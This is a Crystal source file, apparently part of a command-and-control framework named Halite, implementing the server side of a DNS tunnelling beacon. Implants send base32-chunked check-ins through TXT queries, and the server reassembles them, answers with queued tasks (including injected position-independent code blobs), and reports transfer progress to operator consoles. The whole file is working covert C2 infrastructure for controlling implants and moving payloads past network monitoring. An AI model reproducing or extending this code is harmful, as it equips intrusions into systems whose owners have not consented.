module Halite
  # DNS beacon transport, server side (docs/protocol.md "Transports").
  #
  # A DNS check-in is one *exchange* of chunked TXT queries against the
  # listener's UDP socket:
  #
  #   query name:  <sid>.<seq>.<data labels>.<zone>
  #
  #   sid    4 hex chars, random per exchange; sessions are keyed by
  #          (client ip, sid) with a ~60s TTL and a hard entry cap
  #   seq    decimal chunk index; "f<seq>" selects a RESPONSE chunk
  #   data   up to DNS_CHUNK_MAX base32 chars, split by the implant into
  #          <= DNS_LABEL_MAX-char labels. A query whose data is short of
  #          a full chunk (or empty) is the END marker.
  #
  # Reassembly appends each chunk's chars, then runs the check-in and
  # chunks the binary response frame back out the same way. Every query is
  # answered with a TXT record: empty while the request is incomplete
  # (doubles as the ACK), the marker query's reply carries response chunk
  # 0 (fast path), later chunks are fetched with "f<seq>" until a
  # short/empty chunk ends the response.
  #
  # The UDP socket lives in ListenerManager; .handle_datagram is pure
  # datagram logic so specs can drive it without a socket.

  # Wire limits — must match implant/src/dns.c.
  DNS_LABEL_MAX        = 63     # chars per label
  DNS_CHUNK_MAX        = 189    # DNS_LABEL_MAX * 3 data labels per query
  DNS_MAX_REQUEST      = 8192   # raw request body bytes, one exchange
  # Raw response-body cap for one exchange, mirrored by the implant's
  # DNS_MAX_RESPONSE (it aborts the exchange past it). Sized so the
  # largest dispatched task fits a single exchange: an inject task
  # carries the whole PIC blob (~60 KB) as one raw TK_DATA record, which
  # the fetch phase then streams in DNS_CHUNK_MAX chunks.
  DNS_MAX_RESPONSE     = 128 * 1024
  # Char-stream capacity for a raw cap: base32 rounds up per 5-byte group
  # and a check-in's CI_KEY/CI_AGENT_ID TLVs can ride near the raw cap, so
  # size the room from cap + headroom, not cap alone.
  DNS_REQUEST_CAP      = ((DNS_MAX_REQUEST + 256) * 8 // 5) + 16
  # Dispatched-task byte budget for DNS responses: keeps ORDINARY
  # (small-task) responses to a couple of chunks so routine check-ins
  # stay fast. Overflow tasks stay queued for the next check-in (see
  # Store#dispatch_tasks); a single oversized task (an inject blob) goes
  # out regardless — the first-task-always rule — and rides the raised
  # DNS_MAX_RESPONSE cap above.
  DNS_TASK_BUDGET      = 1536_i64
  # Phases under this many packets are routine check-ins and stay quiet in
  # the progress stream; mirrored by implant/src/dns.c (DNS_PROGRESS_MIN).
  DNS_PROGRESS_MIN     = 3
  DNS_SESSION_TTL      = 60.seconds
  DNS_SESSION_CAP      = 1024

  B32_ALPHABET = "abcdefghijklmnopqrstuvwxyz234567"

  # One in-flight reassembly session: accumulated request chars, whether
  # the end marker arrived, and the chunked response once it does. A
  # class (not struct) on purpose: the session table hands out copies of
  # value types, and the read-modify-write cycle below must mutate the
  # stored session, not a temporary.
  class DnsSession
    property chars : String
    property completed : Bool
    property chunks : Array(String)
    # Next request-chunk index expected (lock-step: chunks arrive 0,1,2...).
    # A query repeating an index below this is a retransmission whose ACK
    # reply was lost — it must be answered, but NOT folded in again.
    property expected : Int32
    getter created : Time
    # Implant this session's check-in belongs to, once known: the upload
    # announcement ("pu" query) carries it up front, the processed check-in
    # (CheckinReply#agent_id) confirms it at the end marker. Attribution for
    # the streamed dns_progress hub events.
    property agent_id : String?
    # Request-phase packet total, announced by the implant before it starts
    # uploading (a "pu<total>" query). Drives live upload progress; nil when
    # the exchange is too small to announce one.
    property upload_total : Int64?

    def initialize
      @chars = String.new
      @completed = false
      @chunks = [] of String
      @expected = 0
      @created = Time.utc
      @agent_id = nil
      @upload_total = nil
    end
  end

  # Mirrors implant/src/dns.c's dns_progress_due: ~20 checkpoints across the
  # transfer plus the final packet; phases under DNS_PROGRESS_MIN packets
  # (routine check-ins) stay silent.
  private def self.dns_progress_due(done : Int64, total : Int64) : Bool
    return false if total < DNS_PROGRESS_MIN
    step = total // 20
    step = 1_i64 if step < 1
    (done % step == 0_i64) || (done == total)
  end

  # Streams one transfer-progress line to operator clients: the Qt client
  # renders it in the owning implant's console. Release implants get this
  # too — the counters are protocol, not debug output.
  private def self.broadcast_dns_progress(agent_id : String, direction : String,
                                          done : Int64, total : Int64) : Nil
    Halite.hub.broadcast do |b|
      b.object do
        b.field "type", "dns_progress"
        b.field "agent_id", agent_id
        b.field "direction", direction
        b.field "done", done
        b.field "total", total
      end
    end
  end

  # {client ip, sid} -> session. Guarded by @@dns_mutex; pruned on every
  # datagram (TTL + cap eviction).
  @@dns_sessions = {} of {String, String} => DnsSession
  @@dns_mutex = Mutex.new

  # A parsed check-in query: the question-section tid, the exchange sid,
  # the seq label (decimal chunk index, or "f<k>" for a response fetch)
  # and the data-label chars with the zone suffix stripped.
  private record DnsQuery, tid : UInt16, sid : String, seq : String, data : String

  # Parses one datagram as a query for *zone_labels* (the listener's zone,
  # split on dots; empty when the listener is unknown/bypass). Returns nil
  # for anything else — wrong QR bit, missing question fields, no zone
  # suffix, compression pointers — the implant's retries cover dropped
  # datagrams.
  private def self.parse_dns_query(data : Bytes, zone_labels : Array(String)) : DnsQuery?
    return nil if data.size < 12
    return nil unless (data[2] & 0x80_u8) == 0_u8 # response bit set: not a query
    tid = ((data[0].to_u16 << 8) | data[1].to_u16)

    labels = [] of String
    pos = 12
    loop do
      return nil if pos >= data.size
      len = data[pos].to_i
      pos += 1
      if len == 0
        break
      elsif (len & 0xC0) != 0
        return nil # compression pointer in the question name: unexpected
      end
      return nil if pos + len > data.size
      labels << String.new(data[pos, len])
      pos += len
    end
    return nil if pos + 4 > data.size # QTYPE + QCLASS must follow the name

    # Strip the zone suffix: everything between <seq> and <zone> is payload.
    n_zone = zone_labels.size
    return nil if labels.size < n_zone + 2
    return nil unless labels.last(n_zone) == zone_labels
    data_chars = String.build do |io|
      labels[2...labels.size - n_zone].each { |label| io << label }
    end
    DnsQuery.new(tid: tid, sid: labels[0], seq: labels[1], data: data_chars)
  end

  # Offset just past the question-section QNAME (root label included) —
  # the reply echoes those bytes verbatim.
  private def self.qname_end(data : Bytes) : Int32
    pos = 12
    while pos < data.size
      len = data[pos].to_i
      pos += 1
      break if len == 0 || (len & 0xC0) != 0
      pos += len
    end
    pos
  end

  # Builds the reply datagram: echoes the question section verbatim and
  # appends one TXT answer whose character string is *txt* ("" = empty
  # TXT record = the ACK / fetch terminator).
  private def self.build_dns_response(query : Bytes, tid : UInt16, txt : String) : Bytes
    io = IO::Memory.new
    # header: id, flags (QR=1, RD=1), QDCOUNT=1, ANCOUNT=1, NSCOUNT=0, ARCOUNT=0
    io.write_bytes(tid, IO::ByteFormat::BigEndian)
    io.write_bytes(0x8100_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(1_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(1_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(0_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(0_u16, IO::ByteFormat::BigEndian)
    # question section: the query name (raw bytes) + QTYPE=TXT QCLASS=IN
    # (write, not <<: Slice#to_s(io) would emit the "Bytes[...]" form)
    io.write query[12...qname_end(query)]
    io.write_bytes(16_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(1_u16, IO::ByteFormat::BigEndian)
    # answer: name = compression pointer to the question name (offset 12),
    # then TYPE=TXT CLASS=IN TTL=0 RDLENGTH RDATA
    io.write_bytes(0xC00C_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(16_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(1_u16, IO::ByteFormat::BigEndian)
    io.write_bytes(0_u32, IO::ByteFormat::BigEndian)
    # RDATA is a single character-string: [len][chars...]. Chunks are at
    # most DNS_CHUNK_MAX chars, so the length byte always fits.
    rdata = Bytes.new(txt.bytesize + 1)
    rdata[0] = txt.bytesize.to_u8
    txt.to_slice.copy_to(rdata[1..]) if txt.bytesize > 0
    io.write_bytes(rdata.bytesize.to_u16, IO::ByteFormat::BigEndian)
    io.write rdata
    io.to_slice
  end

  # base32 (RFC 4648, lowercase, unpadded) — mirrors the implant codec.
  # The check-in payload is a binary wire frame, so this operates on bytes
  # in both directions (the *char* accumulator in DnsSession stays a String:
  # base32 chars are ASCII by construction).
  private def self.b32_encode(src : Bytes) : String
    String.build do |io|
      bitbuf = 0_u32
      bitcount = 0
      src.each do |byte|
        bitbuf = (bitbuf << 8) | byte.to_u32
        bitcount += 8
        while bitcount >= 5
          io << B32_ALPHABET[(bitbuf >> (bitcount - 5)) & 0x1F]
          bitcount -= 5
        end
      end
      if bitcount > 0
        io << B32_ALPHABET[(bitbuf << (5 - bitcount)) & 0x1F]
      end
    end
  end

  # Decodes a base32 char stream. Unknown chars decode as 'a' and the
  # trailing partial 5-bit group is dropped (chunk boundaries may fall
  # mid-group) — mirrors the implant decoder. The result is a view into an
  # over-allocated buffer; fine for the immediate process_checkin call.
  private def self.b32_decode(chars : String) : Bytes
    decoded = Bytes.new(chars.size)
    o = 0
    bitbuf = 0_u32
    bitcount = 0
    chars.each_char do |c|
      v =
        case
        when 'a' <= c <= 'z' then c.ord - 97
        when 'A' <= c <= 'Z' then c.ord - 65
        when '2' <= c <= '7' then c.ord - 50 + 26
        else                       0
        end
      bitbuf = (bitbuf << 5) | v.to_u32
      bitcount += 5
      if bitcount >= 8
        decoded[o] = ((bitbuf >> (bitcount - 8)) & 0xFF).to_u8
        o += 1
        bitcount -= 8
      end
    end
    decoded[0, o]
  end

  # Splits a base32 char stream into <= DNS_CHUNK_MAX-char chunks for the
  # response phase. An empty stream becomes a single short "A" chunk
  # (decodes to empty, terminates the fetch loop); an exact multiple of
  # the chunk size gets an empty final chunk so the fetch loop always
  # ends on a short/empty reply.
  private def self.chunk_dns_stream(stream : String) : Array(String)
    return ["A"] if stream.empty?
    chunks = [] of String
    offset = 0
    while offset < stream.size
      chunks << stream[offset, Math.min(DNS_CHUNK_MAX, stream.size - offset)]
      offset += DNS_CHUNK_MAX
    end
    chunks << "" if stream.size % DNS_CHUNK_MAX == 0
    chunks
  end

  # Drops expired sessions, then the oldest ones past the cap.
  private def self.prune_dns_sessions(now : Time) : Nil
    @@dns_sessions.reject! { |_, session| now - session.created > DNS_SESSION_TTL }
    while @@dns_sessions.size > DNS_SESSION_CAP
      oldest = @@dns_sessions.min_by { |_, session| session.created }
      @@dns_sessions.delete(oldest[0])
    end
  end

  # Public entry point (ListenerManager's UDP loop and the specs): handles
  # one datagram from *remote* (client ip) that arrived on the DNS
  # listener *listener_id*. Returns the reply datagram, or nil when the
  # datagram is not a well-formed query for the listener's zone.
  def self.handle_datagram(data : Bytes, remote : String, listener_id : String?) : Bytes?
    listener = listener_id ? store.listener(listener_id) : nil
    if listener_id
      # Deleted/disabled listeners must not keep serving their agents.
      return nil unless listener && listener.enabled
    end
    zone = listener.try(&.domain) || ""
    query = parse_dns_query(data, zone.split('.').reject(&.empty?))
    return nil unless query

    @@dns_mutex.synchronize do
      prune_dns_sessions(Time.utc)
      key = {remote, query.sid}
      session = @@dns_sessions[key]?
      session = @@dns_sessions[key] = DnsSession.new if session.nil?

      # ---- fetch phase: "f<k>" selects response chunk k ----
      if query.seq.starts_with?('f')
        k = query.seq[1..].to_i?
        return nil unless k
        chunk =
          if session.completed && k >= 0 && k < session.chunks.size
            # Serving a real chunk: stream the fetch progress (the server
            # chunked the whole response, so the packet total is known —
            # no implant involvement). Same ~20-checkpoint cadence as the
            # implant's own console line.
            if (agent = session.agent_id) &&
               dns_progress_due(k.to_i64 + 1, session.chunks.size.to_i64)
              broadcast_dns_progress(agent, "fetch", k.to_i64 + 1,
                session.chunks.size.to_i64)
            end
            session.chunks[k]
          else
            ""
          end
        return build_dns_response(data, query.tid, chunk)
      end

      # ---- upload progress announcement: "pu<total>" ----
      # Sent by the implant before it starts uploading a multi-packet
      # request: the seq label carries the packet total, the data label the
      # agent id (the session cannot be attributed from the check-in body
      # until the end marker). Progress then streams from the chunk queries
      # below; the announcement itself just answers the empty ACK.
      if query.seq.starts_with?("pu")
        if total = query.seq[2..]?.try(&.to_i64?)
          session.upload_total = total if total > 0_i64
          session.agent_id = query.data unless query.data.empty?
        end
        return build_dns_response(data, query.tid, "")
      end

      return nil unless query.seq.matches?(/^\d+$/)
      seq_num = query.seq.to_i

      if session.completed
        # Request-phase query on a finished session: a retried (lost
        # reply) marker query. Answer empty; the implant self-heals by
        # fetching chunk 0.
        return build_dns_response(data, query.tid, "")
      end

      if seq_num < session.expected
        # Retransmission of a chunk already folded in (its empty-ACK
        # reply was lost): answer again WITHOUT re-appending, or the
        # reassembled body would carry that chunk twice.
        return build_dns_response(data, query.tid, "")
      end

      # ---- request phase ----
      # Reassemble: append this chunk's chars, capped at the request
      # stream limit so a rogue implant cannot grow a session unbounded.
      room = DNS_REQUEST_CAP - session.chars.size
      session.chars += query.data[0, room] if room > 0
      session.expected = seq_num + 1

      # Fresh chunk folded in (retransmissions returned above): stream the
      # upload progress when the implant announced a packet total up front.
      # The end marker is the final packet, so this also emits the 100% line.
      if (total = session.upload_total) && (agent = session.agent_id) &&
         dns_progress_due(seq_num.to_i64 + 1, total)
        broadcast_dns_progress(agent, "upload", seq_num.to_i64 + 1, total)
      end

      unless query.data.size == DNS_CHUNK_MAX
        # Short or empty chunk = end marker: the request is complete.
        # Decode, run the check-in, chunk the response frame back out.
        session.completed = true
        body = b32_decode(session.chars)
        reply = process_checkin(nil, body, listener_id, remote, DNS_TASK_BUDGET)
        # Attribute the session's response fetches to this check-in's agent
        # (the announcement already did for the upload direction; this also
        # covers exchanges too small to announce).
        session.agent_id = reply.agent_id if reply.agent_id
        session.chunks = chunk_dns_stream(b32_encode(reply.body))
        # Fast path: this reply carries response chunk 0. The implant
        # only fetches f1.. when chunk 0 was full-length.
        return build_dns_response(data, query.tid, session.chunks.first)
      end

      # Incomplete request chunk: an empty TXT doubles as the ACK.
      build_dns_response(data, query.tid, "")
    end
  end
end